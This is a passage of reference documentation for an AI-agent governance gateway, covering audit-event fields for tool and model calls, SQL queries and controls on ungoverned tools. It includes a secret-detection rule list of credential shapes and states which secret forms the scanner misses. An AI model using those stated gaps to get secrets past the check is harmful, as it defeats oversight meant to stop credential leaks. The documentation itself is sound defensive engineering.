| `publish_scan.findings` | array | Up to 32 `{rule, path, line}`: `rule` is a provider key shape (`aws_access_key`, `aws_secret_access_key`, `github_token`, `github_pat`, `anthropic_key`, `openai_key`, `slack_token`), `private_key`, `url_password`, `secret_assignment` (a random-looking value assigned to a name ending in a secret word), `secret_file` (`.env`, an SSH key file, `*.p12`, `.aws/`, …; `line` null) or `too_large` (over 100 MiB). Never the match itself. Any finding refuses the call (`block_reason=publish_content`). |
| `publish_scan.findings_total` | integer | Every finding, including those past the first 32. |

An encoded, compressed, encrypted or split secret, a short password, or one
with none of these shapes is not found.

The publish commit names the ledger rows behind it in trailers:
`GAS-Command` (the grant's `command_id`), `GAS-Publish-Lease`,
`GAS-Writer-Lease` and `GAS-Campaign`.

A `git push` grant (`publish_grants`) records `named_approver`: the approver
who released the publishing lease, or `GATEWAY_APPROVER` in dev (production
removes it). `AXIS_APPROVER` is not it.

### `publish_mismatch` (git push)

Set only on a `git push` refused with `block_reason=publish_mismatch`, and
names the check that refused it.

| Value | Meaning |
|-------|---------|
| `argv_dest` | The push names another remote or ref than the catalog destination. |
| `multi_writer` | Exports from more than one lease that no push landed on this repo has carried. |
| `bad_manifest` | The ledger's export record is unreadable. |
| `writer_is_publisher` | The exporting lease is the one pushing. |
| `frozen_changed` | The frozen copy no longer matches its export record. |
| `grant_mismatch` | The recorded grant does not match the push. |
| `dest_not_file` | The destination branch has a symbolic link or a submodule at, or above, an exported path; a push writes only regular files. |

### `harness`

| Field | Type | Description |
|-------|------|-------------|
| `client` | string \| null | the MCP client's name as it reported it in `initialize` (`claude-code`). The unified daemon answers each `/mcp` request with a fresh MCP server and keeps the last `initialize`'s client for the session's later calls. |
| `client_version` | string \| null | its version |
| `tool_use_id` | string \| null | Claude Code's id for the call (`_meta["claudecode/toolUseId"]`): the id its model asked for (`llm.request.result.tool_use_ids`), its result is recorded under (`llm.ingress`), and the hook's record joins on (§15); `null` from clients that do not send it |
| `agent_id` | string \| null | The harness install: one `agt-<uuid>` per user and harness on this machine, minted on first use beside the ledger (`<AUDIT_DB stem>.agents/`, `GAS_AGENTS_DIR`), pinned by `GAS_AGENT_ID` (`shared/agent_id.js`). Attribution: it grants nothing, and the user it hangs off is the asserted `identity.user`. `null` when there is no ledger path to keep it beside. |
| `conversation_id` | string \| null | The harness conversation the launcher named for this session (`GAS_HARNESS_CONVERSATION_ID`), the one `axis.harness.conversation` binds to the work |

Values are clipped to 256 characters.

### `result`
| Field | Type | Description |
|-------|------|-------------|
| `exit` | integer \| null | process exit code; `null` when not run |
| `duration_ms` | integer \| null | wall-clock execution time |
| `timed_out` | boolean | true if AXIS killed the command |

---

## 5. SQL queries — tool plane

```sql
-- every audited tool call in a session
SELECT data FROM events WHERE session='cc-3f2a…' AND event='axis.toolcall' ORDER BY id;

-- named refuse (D2) — not a crash, not AXIS contain
SELECT data FROM events WHERE event='axis.toolcall'
  AND json_extract(data, '$.admission.decision') = 'refuse';

-- non-zero after admission (failed pytest AND current-AXIS containment)
SELECT data FROM events WHERE event='axis.toolcall'
  AND json_extract(data, '$.outcome') = 'command_error';

-- reconstruct action order
SELECT json_extract(data, '$.command.seq'),
       json_extract(data, '$.command.argv_redacted')
FROM events WHERE session='cc-3f2a…' AND event='axis.toolcall' ORDER BY id;
```

---

## 6. Inference plane — `llm.*` events (`gateway/inference_plane`)

```
host → proxy → [local Lemonade | frontier gateway] → SQLite llm.request
```

**Privacy:** metadata only (model, timing, token counts, char counts). The raw
prompt and completion text are **never** stored — only their character counts.

### 6.1 `llm.request`

```json
{
  "event": "llm.request",
  "time": 1782887300.421,
  "identity": { "session": "cc-lemon", "user": "<your-user>", "user_source": "<your-user-source>", "tenant": "<your-tenant>", "device_id": "<device-hostname>" },
  "policy": { "id": "inference-proxy", "source": "local-control" },
  "campaign_id": "<root-lease-id>",
  "lease_id": "<acting-lease-id>",
  "attributes": {
    "gen_ai.operation.name": "chat", "gen_ai.provider.name": "lemonade",
    "gen_ai.request.model": "Qwen3-8B-GGUF", "gen_ai.response.model": "Qwen3-8B-GGUF",
    "gen_ai.usage.input_tokens": 41, "gen_ai.usage.output_tokens": 12,
    "gen_ai.response.finish_reasons": ["end_turn"],
    "execution_location": "deskside", "axis.turn": 3
  },
  "request": { "seq": 0, "model": "Qwen3-8B-GGUF", "endpoint": "/v1/messages", "stream": true, "messages": 2, "prompt_chars": 148 },
  "decision": "allow",
  "harness": { "client": null, "client_version": null },
  "routing": { "enabled": false, "reachable": false, "decision": null, "complexity": null, "selected_model": null, "tier": "local", "upstream": "<lemonade-url>", "classify_ms": null, "fallback_reason": "router_off" },
  "gpu": null,
  "result": { "status": 200, "duration_ms": 8421, "prompt_tokens": 41, "completion_tokens": 12, "total_tokens": 53, "completion_chars": 63, "stop_reason": "end_turn", "tokens_measured": true }
}
```

### 6.2 Field reference — `llm.request`

| Field | Type | Description |
|-------|------|-------------|
| `time` | number (epoch s) | written when the call ends; start is `time − result.duration_ms / 1000` |
| `request.seq` | integer | 0-based per session |
| `request.model` | string | model sent upstream: `FRONTIER_MODEL` when escalated, `LEMON_MODEL` on the local translation path (`LEMON_TRANSLATE_LOCAL=1`), else the client's model |
| `request.endpoint` | string | `/v1/messages` or `/v1/chat/completions`; for a refused request (`decision=block`), the path it asked for |
| `request.stream` | boolean | SSE response |
| `request.messages` | integer | message count |
| `request.prompt_chars` | integer | flattened prompt length (not the text) |
| `request.tools_removed` | string[] \| absent | Tools taken out of the tool list the model was offered: under `GAS_UNGOVERNED_TOOLS=strip`, MCP tools the gateway does not serve (other servers', and any under its own name that the unified gateway's `/mcp` does not list); under `strip-all` or `refuse`, every tool the gateway does not serve apart from the harness's bookkeeping, provider-defined ones included (its name, or its type when it has none) |
| `request.server_side_removed` | string[] \| absent | With the harness in the session VM (`HARNESS_IN_VM=1`): what was taken out before the request went upstream because it makes the provider act for the harness. `mcp_servers`, `container`, `web_search_options`, and the `type` of each tool that is not a plain one (`custom`, `function`) |
| `request.fields_removed` | string[] \| absent | `mcp_servers` and `container` (a Responses API call: `background` and `prompt`), taken out of the request (`GAS_UNGOVERNED_TOOLS=strip-all\|refuse`): they would have the provider connect to remote MCP servers, run code, work on unwatched, or fill in a prompt it keeps, for the harness |
| `request.betas_removed` | string[] \| absent | `anthropic-beta` values not sent to the frontier (`GAS_UNGOVERNED_TOOLS=strip-all\|refuse`): those for provider-side tools, and any not in `GAS_FRONTIER_BETAS` when it is set |
| `request.headers_dropped` | string[] \| absent | Names (never values) of the harness's headers not sent upstream because they are not on the upstream's allow-list (`GAS_FORWARD_HEADERS`), lowercased, each once per session, at most 64 |
| `request.ungoverned_tool_uses` | string[] \| absent | Names of the calls in the request's history to tools the model was not offered, each call counted once per session (`GAS_UNGOVERNED_TOOLS=strip-all\|refuse`): the D0 check on every request |
| `request.namespaces_expanded` | string[] \| absent | A Responses API call under `GAS_RESPONSES_NAMESPACES=expand`: the namespaces sent upstream as plain functions (`mcp__axis`), whose calls went back to the harness in their namespace |
| `request.retry_of_turn` | integer \| absent | The turn (`attributes."axis.turn"`) this prompt continued instead of opening a new one: its system prompt and messages are those of the request that opened the current turn (on the Responses API: `instructions`, `input`, `previous_response_id` and `conversation`), as when a harness re-sends after a cut stream or an overload. Model, stream, token limits, metadata and `prompt_cache_key` are not compared. Not classified, and the turn keeps its trace and lease as they are, narrowed or held included (§6.8) |
| `decision` | string | `allow` (upstream status < 400) \| `unknown` (upstream error, or no response) \| `block` (with the harness in the session VM, a request other than a message or `count_tokens`, refused on the session channel and not forwarded; in every `GAS_UNGOVERNED_TOOLS` mode, `keep` included, the same for any request but a message, `count_tokens` or a `GET`/`HEAD`, such as the Responses API without `GAS_RESPONSES_UPSTREAM`; `result.status` is `404`; one row per refused request and turn: the same method, URL (its query included) and body, byte for byte, again in the same turn is refused without a row) \| `refused` (not forwarded, `result.status` 400; Claude Code 2.1.121 prints an HTTP 403 as "Failed to authenticate. API Error: 403" and drops the message, so the refusal is a 400 that carries it. `request.refusal` says why: `ungoverned_tool`, under `GAS_UNGOVERNED_TOOLS=refuse` the session called a tool it was not offered, and every later model call in the session is refused too; `harness_release`, under `GAS_HARNESS_QUALIFICATION=enforce` the harness release may not run here, `harness.release` says where it stands; or, with no `request.refusal`, under `strip`, `strip-all` and `refuse`, a Responses API call carried `previous_response_id` or `conversation`, history the provider keeps, `result.status` 400) |
| `request.refusal` | string \| absent | On `decision=refused`, the reason when it has one: `ungoverned_tool` or `harness_release` |
| `harness.release` | object \| absent | The harness release the call's User-Agent names (`shared/harness_release.js`): `status` (`pinned`, `qualified`, `unqualified`, `other_harness`: a harness other than `GAS_HARNESS`'s, `unidentified`), `harness` and `version` (null when unidentified). The harness's own word, against the pinned `harness/releases.json` |
| `result.status` | integer | upstream HTTP status; `502` when the upstream could not be reached |
| `result.duration_ms` | integer | wall-clock time |
| `result.prompt_tokens` | integer \| null | input tokens, all of them: from Anthropic, its `input_tokens` with the tokens read from and written to the prompt cache added, as Anthropic counts those apart |
| `result.cache_read_tokens` | integer \| absent | of `prompt_tokens`, those read from the provider's prompt cache (Anthropic `cache_read_input_tokens`, OpenAI `cached_tokens`); absent when the upstream did not say |
| `result.cache_creation_tokens` | integer \| absent | of `prompt_tokens`, those written to the prompt cache (Anthropic `cache_creation_input_tokens`); absent when the upstream did not say |
| `result.completion_tokens` | integer \| null | output tokens |
| `result.completion_chars` | integer \| null | completion char count |
| `result.stop_reason` | string \| null | model stop reason |
| `result.tokens_measured` | boolean | true when the upstream reported `prompt_tokens` and/or `completion_tokens`; false if both are null. This is **not** node coverage. |
| `result.total_tokens` | integer \| null | `prompt_tokens + completion_tokens` treating a missing side as 0; **null** when neither was reported. |
| `result.tool_use_ids` | string[] | The tool calls the response asked for (Anthropic `tool_use` blocks, OpenAI `tool_calls`, streamed or not; on the local translation path, the ids the harness got). Each is the `harness.tool_use_id` of its `axis.toolcall` (§8). Empty when the response asked for none; at most 64. |
| `result.provider_refusal` | string \| absent | `usage_policy` when the frontier, or the Responses upstream, answered 400 with a usage policy in its error message (`error.message`, or a top-level `message`). The harness gets one line, "The model provider refused this request under its usage policy.", and the tools the gateway had taken out (under `strip` or `strip-all`) when any were. The provider's own text is not forwarded and is not on this row; the gateway log keeps the message, clipped. The call stays `decision=unknown` at status 400 |
| `harness.client` / `harness.client_version` | string \| null | MCP client name/version once the unified daemon has seen `initialize`. Join key. |
| `harness.agent_id` / `harness.conversation_id` | string \| null | The harness install and conversation, as on `axis.toolcall` (§4) |
| `campaign_id`, `lease_id` | string \| omitted | Derived join keys once a lease is bound (§10). On the unified daemon the turn child is minted at classify, before this event, so `lease_id` is **this turn's** child (same lease as the turn's device samples and `axis.toolcall`). `campaign_id` is that lease's root. **Omitted** when unbound (standalone proxy). Observational; the lease graph is the source. |
| `routing.tier` | string | `local` \| `frontier` \| `responses` (a Responses API call, sent to `GAS_RESPONSES_UPSTREAM` past the router): where the call actually ran. Always set, router on or off, except on a `refused` call, which ran nowhere and has `routing: null` |
| `routing.enabled` | boolean | semantic router configured |
| `routing.reachable` | boolean | router answered; `false` when off, on error or timeout, or with no prompt text |
| `routing.selected_model` | string \| null | model the router recommended; kept when the call stayed local anyway |
| `routing.decision`, `routing.complexity` | string \| null | router labels; `decision` is `forced-frontier` under `LEMON_FORCE_FRONTIER=1` |
| `routing.upstream` | string | base URL the call was sent to |
| `routing.classify_ms` | integer \| null | router round trip |
| `routing.fallback_reason` | string \| null | Why this call did not follow a live classify: `null` (router answered) \| `router_off` \| `router_unreachable` \| `empty_prompt` \| `no_frontier_key` \| `forced_frontier`. Router-off and router-unreachable are distinct. |
| `attributes."gen_ai.request.model"` | string | model the client asked for |
| `attributes."gen_ai.response.model"` | string | same as `request.model` |
| `attributes."gen_ai.provider.name"` | string | `lemonade` \| `frontier` \| `responses` |
| `attributes."gen_ai.usage.input_tokens"`, `…output_tokens` | integer \| null | same as `result.prompt_tokens` / `completion_tokens` |
| `attributes."gen_ai.usage.cache_read.input_tokens"`, `…cache_creation.input_tokens` | integer \| absent | same as `result.cache_read_tokens` / `cache_creation_tokens`, and absent with them. Both are counted in `gen_ai.usage.input_tokens`, as OpenTelemetry has it |
| `attributes.execution_location` | string | `deskside` \| `cloud`; follows `routing.tier`, and for `responses` whether `routing.upstream` is on this machine |
| `attributes."axis.turn"` | integer \| null | turn within the session (§8) |
| `gpu` | object \| null | GPU consumption of this call, local tier only (§9.2) |

**`llm.session_start.governance`** says what this gateway enforced for the
session: `ungoverned_tools` (`GAS_UNGOVERNED_TOOLS`: `keep`, `strip`,
`strip-all`, `refuse`) and `harness_qualification` (`mode` `record` or `enforce`,
the `digest` of the releases file in force, and `reason` `ok`, or why it could
not be used). A qualified harness release runs under `enforce` only when
`ungoverned_tools` is `refuse` (`shared/harness_release.js`).

**Routing never retries.** The router fails open: off, unreachable, or erroring
means `local`. A frontier recommendation without a frontier key also runs
`local`; `routing.selected_model` still names the frontier model. Those cases
are labelled in `routing.fallback_reason` so router-off and router-unreachable
are not the same row. A failed upstream call is not retried on the other tier;
it is `decision=unknown`.

**Tokens are measured, not estimated.** They are the upstream's reported
usage; `null` when the upstream reports none (`0` on the opt-in local
Anthropic→OpenAI translation path). Total is input + output and is not stored.

### 6.3 SQL queries — inference plane

```sql
-- every LLM call in a session
SELECT data FROM events WHERE session='cc-lemon' AND event='llm.request' ORDER BY id;

-- token spend per model
SELECT json_extract(data, '$.request.model'),
       SUM(CAST(json_extract(data, '$.result.completion_tokens') AS INTEGER))
FROM events WHERE event='llm.request' GROUP BY 1;

-- GPU energy per campaign / lease / user (per-turn: also group attributes.axis.turn)
SELECT campaign_id, lease_id, json_extract(data, '$.identity.user'),
       SUM(json_extract(data, '$.gpu.energy_joules'))
FROM events WHERE event='llm.request' GROUP BY 1, 2, 3;

-- correlate both planes for a session
SELECT json_extract(data, '$.time'), json_extract(data, '$.event')
FROM events WHERE session='cc-lemon' ORDER BY id;

-- tier mix
SELECT json_extract(data, '$.routing.tier'), COUNT(*)
FROM events WHERE event='llm.request' GROUP BY 1;
```

### 6.4 Routing response headers (`x-lemon-*`)

| Header | Value |
|--------|-------|
| `x-lemon-router` | `on` \| `off` |
| `x-lemon-tier` | `local` \| `frontier` |
| `x-lemon-selected-model` | model name |
| `x-lemon-complexity` | e.g. `needs_reasoning:hard` |
| `x-lemon-fallback-reason` | present only when `routing.fallback_reason` is non-null |

### 6.5 Tokenomics record

One `llm.request` is one measured request record. Where each item lives:

| Item | Field |
|------|-------|
| Local or cloud execution | `routing.tier` / `attributes.execution_location` |
| Requested / resolved model | `attributes."gen_ai.request.model"` / `request.model` |
| Input / output / total tokens | `result.prompt_tokens` / `result.completion_tokens` / their sum; of the input, cached: `result.cache_read_tokens`, `result.cache_creation_tokens` |
| User | `identity.user` (trust level in `identity.user_source`) |
| Start / completion time, latency | `time − result.duration_ms / 1000` / `time` / `result.duration_ms` |
| Outcome, error | `decision`, `result.status`, `result.stop_reason` |
| Fallback | `routing.fallback_reason`. `no_frontier_key` keeps `routing.selected_model` as the frontier name while `routing.tier=local`. Router off is `router_off`; dead router is `router_unreachable` — those are not the same. |
| Measurement source | `ingest_source`, `identity.device_id`; `result.tokens_measured`; tokens are upstream-reported (exact). GPU joules are `gpu.energy_kind=estimated`. No dollar spend. |
| Sequence | `request.seq` (per session), `event_id` |
| Schema version | `schema_version` |
| Session, turn, piece of work | `identity.session`, `trace_id`, `campaign_id` |
| Workload join | `harness.client` / `harness.client_version` on `llm.request` and `axis.toolcall` |
| Agent install, conversation | `harness.agent_id`, `harness.conversation_id` (§4) |

Not emitted: MCP-server inventory, spend, or node-level coverage.
One gateway session serves one agent client. `harness.agent_id` is GAS's own install id; §16 maps it to DefenseClaw's.

### 6.6 `llm.ingress` (`GAS_INGRESS=on`)

One row per tool result, the first time the proxy sees it (the harness
re-sends its history on every request; a result is keyed by `tool_use_id` and
digest). Written before the request is routed. Carries `turn`, the §10 join
fields when a lease is bound, `request_seq` (the `request.seq` of the request
the result first arrived in: the model call it fed, §8), and `ingress`:

| Field | Meaning |
|-------|---------|
| `tool_use_id`, `tool` | The call the result answers and the tool that produced it, from the request's own `tool_use` / `tool_calls` |
| `source_class` | `workspace` when `tool` is in `GAS_WORKSPACE_TOOLS` (default: the gateway's own `mcp__axis__run`, `mcp__axis__session_info`, `mcp__axis__install_packages`, `mcp__axis__submit_plan`, `mcp__axis__ask_user`, `mcp__axis__permission` and file tools `mcp__axis__read`, `…write`, `…edit`, `…glob`, `…grep`, and the harness's `TodoWrite`, `TaskCreate`, `TaskGet`, `TaskList`, `TaskUpdate`, `AskUserQuestion`, `EnterPlanMode` and `ExitPlanMode`), else `outside` |
| `digest` | `sha256:` of the result's text. The join to `axis.taint` and to `admission.evidence` `ingress` |
| `chars`, `hidden_chars`, `smuggled_chars` | Length; characters a reader would not see (HTML comments, zero-width and bidi controls, tag characters); characters spelled by Unicode tag characters, which the consult reads as the ASCII they spell |
| `scanned_chars`, `truncated` | How much DefenseClaw read (`GAS_INGRESS_SCAN_CHARS`, in 16K-character pieces; a piece DefenseClaw's 200 ms scan cap stops is asked again in 4K pieces); `truncated` when the result was longer |
| `consult` | DefenseClaw's verdict on the text as on a prompt (`producer`, `class`, `verdict`, `reachable`, `severity`, `rule_ids`, `latency_ms`, `policy_digest`, the policy that judged, and `reason` when DefenseClaw did not answer; the worst piece wins), or `null` with `DEFENSECLAW_CONSULT=off` and for GAS's own words (`own_words`). Command and path rules (`CMD-*`, `PATH-*`) do not count on content: they move to `ignored_rule_ids`, and a verdict that rested only on them has `class` `clean`. A cached verdict is judged again, as a new row, once a newer one shows a different `policy_digest` |
| `withheld` | `class` is `malicious`, `HIGH` or `CRITICAL`: the model got a fixed notice with the digest instead of the result, and the kind of finding in plain words when the rule ids name one (a prompt injection, a credential, an attempt to send data out, company or personal data); the rule ids are only here. Also when `class` is `unreachable` because no answer came in time (`reason` "DefenseClaw did not answer within N ms", asked once more first, or DefenseClaw's "HTTP 504"): the notice says the result could not be checked and that the call already ran, so it is not to be repeated |
| `trusted_origin` | A `web_fetch` result whose digest is one the gateway returned as not tainting: a page from a catalog trusted prefix as returned (§3.9.1 `trusted`), or GAS's own refusal or failure message. It does not taint as `outside_source`. False when the harness carried back anything but the text as sent |
| `own_words` | `true` for a `web_fetch` refusal or failure that came back exactly as the gateway returned it: the text is GAS's, holds nothing the site sent, and is not sent to DefenseClaw or the classifier, so DefenseClaw being down does not taint it. Absent otherwise |
| `fallback` | With `GAS_INGRESS_FALLBACK=router`, on a page from a trusted prefix whose `consult` is `unreachable` with no rule matched: the semantic router's check in DefenseClaw's place, before the request went on (`producer` `semantic-router`, `verdict` `no_flag`, `flagged` or `no_answer`, `confidence`, `pieces`, `latency_ms`, and `reason` when it did not answer). `no_flag` passes the page untainted and unwithheld; `flagged` withholds it and taints as `classifier_flag`; `no_answer` leaves the result as `consult` left it. It reads for instruction overrides only, so no other result gets it. Absent otherwise |
| `taint` | Why the result taints the session, empty when it does not: `outside_source`, `consult_veto`, `consult_confirm`, `consult_unreachable`, `unscanned`, `classifier_flag` (from `fallback`), and `defenseclaw_chain` (below). A result withheld for want of a timely answer has neither `consult_unreachable` nor `unscanned`, and has `consult_confirm` when another of its pieces matched a rule |
| `screen`, `hook_event` | With `DEFENSECLAW_SESSION=on`, a second row for each `run` result: `screen` `post_run`, written by the tool plane as the call returns, before the harness sees the result. `hook_event` is how the call was reported to DefenseClaw (`PostToolUse`, `PostToolUseFailure`, `PermissionDenied`), and `consult` its verdict on the result. A `chain.*` rule id there taints with `defenseclaw_chain`. Absent on the proxy's own rows |

The summary a compacted conversation starts with (§6.9) is screened the same
way, as a row with `tool` `compaction_summary`, `tool_use_id` null and
`source_class` `workspace`: the harness wrote it from what the model had read,
so the rules read it, a veto taints the session, and a withheld summary is
replaced by a notice.

Never the result's text.

### 6.7 `llm.ingress_classified` (`GAS_ROUTER_CHECKS=on`, experimental)

One row per result the router's jailbreak check read in the background: every
result the rules did not withhold, outside ones included. Written when the
verdict is in (or the deadline passed), after the request went on. `ingress`
carries `tool_use_id`, `tool`, `source_class`, `digest` (the join to §6.6 and
`axis.taint`), `classifier` (`producer` `semantic-router`, `verdict`
`flagged` \| `no_flag` \| `no_answer`, the highest `confidence` among flagged
pieces, `pieces` (how many pieces of at most 500 bytes it went to the router
in; null when the deadline passed first), `latency_ms`, and `reason` when there was
no answer that counts), and `taint`: `classifier_flag` or
`classifier_unreachable`, or empty. `request_seq` as on `llm.ingress`.
Never the result's text.

### 6.8 `llm.turn_classified`

One row per user prompt, written before the turn's first model call is routed:
the selector's envelope proposal for the turn. On the unified daemon the broker
mints the turn's child lease from it in the same request. In the turn's trace,
with `turn`, `envelope`, `category`, `approval`, `egress`, `scores_digest`,
`source` (the selector that answered; `replay` or `keyword` in dev,
`fail_closed` when none did), `cross_check`, `task_digest`,
`task_source`, `consult` (DefenseClaw's verdict on the prompt),
`classify_ms` (from the start of that check, which runs beside the selector,
to the classification; null when the classification failed closed) and
`hidden_chars`. `cross_check` is null: the `llm` selector no longer checks
its pick. Records written before that may carry the check against LAYA's top
label (the removed `AXIS_SELECTOR_CROSSCHECK`): then `label`
(the model's pick), `laya_top` (null when LAYA named none), `agreed` (the
same label), `granted` (the label the turn got, null when it was not
confirmed: the row is then held for an approver, `approval`
`require_approval`) and, when LAYA failed, `error`: the code or name of LAYA's error
(such as `ERR_MODULE_NOT_FOUND`), never its message. `continuation: true`
when the whole prompt matches a retry or approval notice ("try again",
"the approver has approved it"). Task references and status questions do
not match. The flag is omitted when the prompt does not match or when the
selector failed. The row still records the selector's proposal. When the
gateway can use the previous turn's classification, `axis.approval.carried`
(§3.12) records actual approval reuse. A veto or confirmation from the
current prompt check takes precedence; a confirmation never reuses a prior
approval or lease on that turn. Never the prompt. A request is a user prompt when its last
message is a user message without a tool result and it is not part of a
compaction (§6.9). A prompt whose system prompt and messages are those of the
request that opened the current turn is a retry: it continues that turn and is
not classified again (`llm.request.request.retry_of_turn`, §6.2). Once another
turn has opened, the same prompt is a new turn.

### 6.9 `llm.compaction`

The harness compacted the conversation. Claude Code (2.1.121) does it in two
requests, on its own when the context fills and on `/compact`: one asks the
model for a summary (its instruction, "CRITICAL: Respond with TEXT ONLY. Do NOT
call any tools", is a text block of the last user message, beside the pending
tool results when automatic), and the next starts a new history whose only user
message is the summary. Neither is a user prompt: both stay in the current
turn, with its trace and lease, and neither is classified. `compaction` carries:

| Field | Meaning |
|-------|---------|
| `phase` | `requested` (the request that asks for the summary) \| `continued` (the request that carries it) |
| `messages` | the request's message count |
| `messages_before` | `continued` only: the previous request's message count |
| `summary` | `continued` only: `digest` and `chars` of the summary (the digest of its `llm.ingress` row, §6.6), and `withheld` when the rules withheld it |

With `turn`, `request_seq` and the §10 join fields. Any other new history (a
`/clear`, then a prompt) is a user prompt as before. Never the summary's text.

### 6.10 `llm.session_start`, `llm.session_end`

The inference plane's bookends: `identity`, `policy`, `platform` on start (as
§3.1), the §10 join fields and `telemetry` (proxy coverage, as §3.3) on end.
They share the session trace (§8) with `axis.session_start` and
`axis.session_end` on the unified daemon.

### 6.11 `llm.native_call` (`GAS_NATIVE_FILE_TOOLS=staged`)

A harness in the session VM may run Claude Code's own Read, Edit and Write on
its view of the project, and ask for its Bash, which GAS runs (below). The unified gateway holds each response from its
first tool call and judges every native call before Claude Code sees it
(`gateway/inference_plane/native_hold.js`, `gateway/tool_plane/native_files.js`):
the file must be under `/work/project`, a write must not name a path GAS never
syncs and the turn's lease must not be ReadOnly, and the policy engines judge
it as the file tool it stands for. A refused call reaches Claude Code as a call
to the gateway's `native_denied` tool, which answers with the reason. A GAS
call in a response that also releases a native write is refused the same way
(`split`), so the model makes it again after the write. One row per such call,
with `turn`, `request_seq` (the request whose response carried it) and the §10
join fields. `native_call` carries:

| Field | Meaning |
|-------|---------|
| `tool_use_id` | the call's id, which the harness's later requests carry |
| `tool` | `Read`, `Edit`, `Write`, `Bash`, or the split GAS tool's name |
| `path` | the file relative to the work's root; null when the call named none under `/work/project`. Every lease shows at the same path in the VM, so `lease_id` and this path say whose file it is |
| `verdict` | `allow` \| `deny` |
| `reason` | `deny` only: what the model was told |
| `split` | a GAS call refused for coming beside a native write, or a Bash call refused for coming after another call |
| `expired` | refused because no verdict came within `GAS_HOLD_WAIT_S` |
| `ran` | Bash only: whether its command executed (`false`: refused at admission or approval, after the hold allowed it down run's path) |
| `command_sha256` | Bash only: `sha256:<hex>` of the command, exactly as the model wrote it |
| `command_id` | Bash only: the run's `command_id`, which joins its `axis.toolcall.intent`, `axis.receipt.redeemed` and `axis.toolcall` rows |

Never the call's content.

Claude Code's own Bash is never released to the harness: under #100's guest
profile the harness may not start a process. GAS checks the call against its
table (`command`, an optional `description`, a `timeout` of at most 120000 ms,
`run_in_background` only `false`; any other argument refuses it), then runs it
at the hold down the run tool's own path: admission, approval when the lease
needs it, a receipt, then AXIS as the tool user under the turn's lease at
`/work/project` (`gateway/tool_plane/native_bash.js`). The receipt, its
`axis.toolcall.intent` and its `axis.toolcall` carry `native`:
`{ tool, tool_use_id, command_sha256, argv_sha256 }`, and the helper redeems it
only for that argv. Bash calls run in the order the response made them, each
after the last one's copy back into the view; one after any call that is not
a Bash that ran is refused (`split`) with the same text every time, and so is
one while edits from an earlier response are not committed yet. An `export`
or a `git push` from Bash is refused (`egress_refused`); it goes through the
run tool. Claude Code gets the call as one to the gateway's `native_bash`
tool, which hands back that run's result once, to that `tool_use_id` with
that exact command, and runs nothing.

After receipt issuance and command start, user cancellation only cancels
delivery of results. It does not revoke execution.

### 6.12 `llm.native_commit` (`GAS_NATIVE_FILE_TOOLS=staged`)

Only `per_call` supports the native view. `native_commit` records the mode
pair, selected `policy_digest`, starts, invocation and `wall_ms`. A batch of
writes takes one AXIS apply; dropping changes takes none. An apply failure
can leave invocation unknown. A successful write does not itself attest
enforcement. Native Bash has its own `axis.toolcall`.

At a sync point (a request that offers tools and carries a result for every
native write announced), before the request goes upstream, the gateway
commits what the harness wrote in its view: each change it saw is justified
by the calls announced for its file (`gateway/tool_plane/native_commit.js`),
then applied to the turn's lease by the tool user under the lease's AXIS
policy. A conflict (a call changed the lease's file since the view's copy)
is not applied, and the call's result reaches the model as an error that
says so; divergence (a change nothing explains) applies nothing and stops
the session. A change with no call that takes a file back to a state it held
this session is Claude Code's rewind, applied as a revert: a state from an
earlier lease is judged again as a Write of that content under this one, and
a refused rewind has its view copy reset, with a note to the model in the
request. The commit runs under the lease the harness's view holds, the one
its calls were granted under, even after the turn moved on; a lease revoked
otherwise, or gone from the session sandbox, before its calls were kept has
them dropped instead: nothing applied, each result rewritten to say so. One
row per commit that changed, took or refused anything, and per drop, with
`turn`, `request_seq` and the §10 join fields (`lease_id` is the lease written,
or the one whose calls were dropped). `native_commit` carries:

| Field | Meaning |
|-------|---------|
| `scan_id` | the runner's scan the commit read |
| `applied` | `[{ path, before, after, provenance, tool_use_ids }]`: each file written, relative to the work's root, its BLAKE3 hashes (null for none), `call` or `rewind`, and the calls that made it (none for a rewind) |
| `conflicts` | `[{ path, provenance, tool_use_ids }]`: not applied; the view's copy reset to the lease's |
| `rewinds_refused` | `[{ path, reason }]`: rewinds the policy refused; the view's copy reset to the lease's |
| `dropped` | `[{ path, tool_use_ids }]`, on a drop only: calls not kept; the view is reset at its next fill |
| `dropped_because` | on a drop only: `lease_revoked`, `lease_gone` (it left the session sandbox), `row_withdrawn` (its catalog row was withdrawn) or `turn_ended` (the next turn's fill came first) |
| `lease_id` | the lease written, or whose calls were dropped |
| `apply_refused` | on a refused apply only: why AXIS (or the lease's policy, when none passes its pin) refused writing the changes into the lease. Every change had been judged first, so this is a fault in GAS: nothing applied, the session stopped, every later request refused with the reason |
| `baseline` | paths taken as the harness's own, never applied (the native baseline beside the catalog; `axis.session_start` `native_file_tools`) |
| `divergence` | `[{ path, why }]`: nothing applied, the session stopped |
| `applied_by` | `tool_user`: the harness wrote the view, the tool user (uid 10001) wrote the lease |

Never the files' content.

---

## 7. Privacy — no raw text stored

The inference plane records **metadata only**: model, timing, token counts, and
prompt/completion **character counts**. The raw user prompt and the LLM answer
are never written to the audit DB. (There is deliberately no opt-in to store
them.) The tool plane likewise persists only the **redacted** argv, never the
raw command — see §4.

---

## 8. OTEL envelope + per-turn traces

Every event carries an OTEL-shaped envelope (additive — SQLite is the source of truth).

| Field | Description |
|-------|-------------|
| `event_id` | uuid, globally unique |
| `schema_version` | `"1.2"` on `axis.*` tool-plane events; `"1.1"` on `llm.*` |
| `ingest_source` | `axis-mcp` \| `lemonade-proxy` |
| `trace_id` | 32-hex per-turn trace id |
| `span_id` | 16-hex this event's span |
| `parent_span_id` | turn's root span; on the unified gateway, an `axis.toolcall` is under the `llm.request` that asked for it and an `llm.ingress` (or `llm.ingress_classified`) under the call that returned it (§8.2) |
| `links` | OpenTelemetry span links, absent when there are none: `[{ trace_id, span_id, attributes: { "gas.link.type", … } }]`, the causal edges that are not the parent (§8.2); the link types are GAS's own |
| `resource` | OTEL Resource (service.name, service.namespace, …) |

**Trace model:** one user prompt + all LLM/tool calls it triggers = one `trace_id`.
The inference proxy is the trace authority; it writes to `AXIS_TRACE_STATE`, which
the tool connector reads. On the unified gateway a turn opens with
`llm.turn_classified` and ends with `axis.turn_end` (§3.15) when the next turn
revokes its leases; both carry the turn's `trace_id`. A compaction (§6.9) is not
a prompt: it stays in the turn's trace, as does a harness's retry of the prompt
that opened the turn (§6.8).

**Session lifecycle events** (`session_start` / `session_end`) bracket the whole
session rather than a single turn, so they carry a **session-scoped** trace: both
share one `trace_id`, each has its own `span_id`, and `parent_span_id` is `null`
(they are roots). On the unified daemon both planes' bookends share it. A
